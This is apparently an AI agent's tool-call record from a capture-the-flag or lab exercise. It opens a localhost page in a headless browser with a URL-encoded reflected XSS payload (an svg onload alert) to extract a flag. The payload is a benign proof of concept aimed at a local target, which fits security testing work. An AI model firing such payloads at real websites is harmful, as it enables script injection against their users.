# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, open XSS payload URL and eval JS to capture alert text and DOM flag","directly_call_identifier":"browser_xss_flag_extract","directly_call_tool_name":"use_browser","directly_call_tool_params":"{\"op\": \"open\", \"url\": \"http://127.0.0.1:32806/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E\", \"headless\": \"yes\", \"timeout\": 15}","next_movements":[{"id":"headless_xss_flag_extract","op":"doing"}]}
```

